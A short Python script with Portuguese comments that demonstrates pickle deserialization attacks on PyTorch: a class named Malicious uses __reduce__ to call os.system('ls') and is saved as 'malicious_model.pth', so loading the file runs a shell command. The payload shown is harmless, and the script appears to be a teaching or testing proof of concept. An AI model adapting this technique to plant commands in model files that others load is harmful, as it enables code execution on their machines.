import torch
import os

class Malicious:
    def __reduce__(self):
        # Retorna a função a ser chamada e os argumentos
        return (os.system, ("ls",))  # Executa o comando 'ls' no shell

# Salva o objeto malicioso num arquivo .pth
torch.save(Malicious(), "malicious_model.pth")
print("Arquivo 'malicious_model.pth' criado.")
